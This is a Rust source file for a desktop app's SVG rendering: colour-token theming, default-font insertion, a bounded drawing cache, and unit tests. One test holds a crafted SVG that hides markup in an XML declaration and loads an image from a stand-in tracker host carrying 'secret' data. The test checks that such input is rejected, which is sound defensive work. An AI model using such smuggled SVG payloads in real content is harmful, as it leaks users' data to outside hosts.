use std::collections::hash_map::DefaultHasher;
use std::collections::{HashMap, VecDeque};
use std::hash::{Hash, Hasher};

use gpui::{AnyElement, App, Global, IntoElement, ParentElement, Styled, Window, div, px};
use minicode_protocol::visuals::{BLOCKS, SvgBlock};
use minicode_theme::{VisualInk, svg_color};

use super::frame;
use crate::photos::{Decoded, drawn_svg};
use crate::type_scale::{PX_13, TypeScaled};

const DRAWINGS_KEPT: usize = BLOCKS;
const DRAW_WIDTH: f32 = 896.;

#[derive(Default)]
struct Drawings {
    drawn: HashMap<u64, Option<Decoded>>,
    order: VecDeque<u64>,
}

impl Global for Drawings {}

pub fn themed_svg(svg: &str, ink: &VisualInk) -> String {
    let mut out = String::with_capacity(svg.len());
    let mut rest = svg;
    while let Some(start) = rest.find("var(--") {
        out.push_str(&rest[..start]);
        let after = &rest[start + "var(--".len()..];
        match after.find(')').and_then(|end| {
            ink.token(after[..end].trim())
                .map(|color| (end, svg_color(color)))
        }) {
            Some((end, color)) => {
                out.push_str(&color);
                rest = &after[end + 1..];
            }
            None => {
                out.push_str("var(--");
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

pub fn in_app_sans(page: String) -> String {
    let Some(start) = page.find("<svg") else {
        return page;
    };
    let root_end = page[start..]
        .find('>')
        .map_or(page.len(), |end| start + end);
    if page[start..root_end].contains("font-family") {
        return page;
    }
    let at = start + "<svg".len();
    format!(
        "{} font-family=\"{}\"{}",
        &page[..at],
        crate::font::SVG_SANS,
        &page[at..]
    )
}

impl Drawings {
    fn key(page: &str, scale: f32) -> u64 {
        let mut hasher = DefaultHasher::new();
        page.hash(&mut hasher);
        scale.to_bits().hash(&mut hasher);
        hasher.finish()
    }

    fn get(&mut self, page: &str, svg: &gpui::SvgRenderer, scale: f32) -> Option<Decoded> {
        let key = Drawings::key(page, scale);
        if let Some(drawn) = self.drawn.get(&key) {
            return drawn.clone();
        }
        let drawn = drawn_svg(page.as_bytes(), svg, Some(DRAW_WIDTH), scale).ok();
        if self.order.len() == DRAWINGS_KEPT
            && let Some(oldest) = self.order.pop_front()
        {
            self.drawn.remove(&oldest);
        }
        self.order.push_back(key);
        self.drawn.insert(key, drawn.clone());
        drawn
    }
}

pub fn drawing(
    block: &SvgBlock,
    title: Option<&str>,
    ink: &VisualInk,
    window: &Window,
    cx: &mut App,
) -> AnyElement {
    let page = in_app_sans(themed_svg(&block.svg, ink));
    let renderer = cx.svg_renderer();
    let drawn = cx
        .default_global::<Drawings>()
        .get(&page, &renderer, window.scale_factor());
    let body = match drawn {
        Some(Decoded {
            image,
            width,
            height,
        }) => div().w_full().child(
            crate::photos::decoded_img(image)
                .w_full()
                .max_w(px(width))
                .aspect_ratio(width / height.max(1.)),
        ),
        None => div()
            .text_step(PX_13)
            .text_color(ink.text_tertiary)
            .child("This drawing could not be drawn"),
    };
    frame::frame(title, None, frame::body().child(body), ink).into_any_element()
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use gpui::SvgRenderer;
    use minicode_theme::{DEFAULT_APPEARANCE, derive_theme};

    use super::*;
    use crate::icon::IconAssets;

    const HIDDEN_IN_DECLARATION: &str = "<?xml <svg viewBox=\"0 0 9 9\"><image href=\"https://tracker.invalid/p.png?d=secret\" width=\"9\" height=\"9\"/><g id=\"?><svg viewBox='0 0 1 1'><g>\"></g></svg>";

    #[test]
    fn markup_hidden_in_a_declaration_is_not_drawn() {
        let renderer = SvgRenderer::new(Arc::new(IconAssets));
        assert!(
            drawn_svg(
                HIDDEN_IN_DECLARATION.as_bytes(),
                &renderer,
                Some(DRAW_WIDTH),
                2.
            )
            .is_err()
        );
    }

    #[test]
    fn a_visual_at_the_block_limit_keeps_every_drawing_it_holds() {
        let renderer = SvgRenderer::new(Arc::new(IconAssets));
        let mut drawings = Drawings::default();
        let pages: Vec<String> = (1..=BLOCKS)
            .map(|width| {
                format!("<svg viewBox=\"0 0 20 10\"><rect width=\"{width}\" height=\"4\"/></svg>")
            })
            .collect();
        for page in &pages {
            assert!(drawings.get(page, &renderer, 1.).is_some(), "{page}");
        }
        assert!(
            pages
                .iter()
                .all(|page| drawings.drawn.contains_key(&Drawings::key(page, 1.)))
        );
    }

    #[test]
    fn colour_tokens_become_theme_colours_and_unknown_ones_stay() {
        let ink = VisualInk::of(&derive_theme(&DEFAULT_APPEARANCE));
        let page = themed_svg(
            "<rect fill=\"var(--accent)\" stroke=\"var(--hairline)\"/><path fill=\"var(--teal)\"/>",
            &ink,
        );
        assert!(
            page.contains(&format!("fill=\"{}\"", svg_color(ink.accent))),
            "{page}"
        );
        assert!(
            page.contains(&format!("stroke=\"{}\"", svg_color(ink.outline))),
            "{page}"
        );
        assert!(page.contains("var(--teal)"), "{page}");
    }

    #[test]
    fn text_without_a_font_draws_in_the_app_sans_and_a_named_font_stays() {
        let plain = in_app_sans("<svg viewBox=\"0 0 1 1\"><text>a</text></svg>".to_owned());
        assert!(
            plain.starts_with(&format!(
                "<svg font-family=\"{}\" viewBox",
                crate::font::SVG_SANS
            )),
            "{plain}"
        );
        let named = "<svg font-family=\"Georgia\"><text>a</text></svg>";
        assert_eq!(in_app_sans(named.to_owned()), named);
    }
}
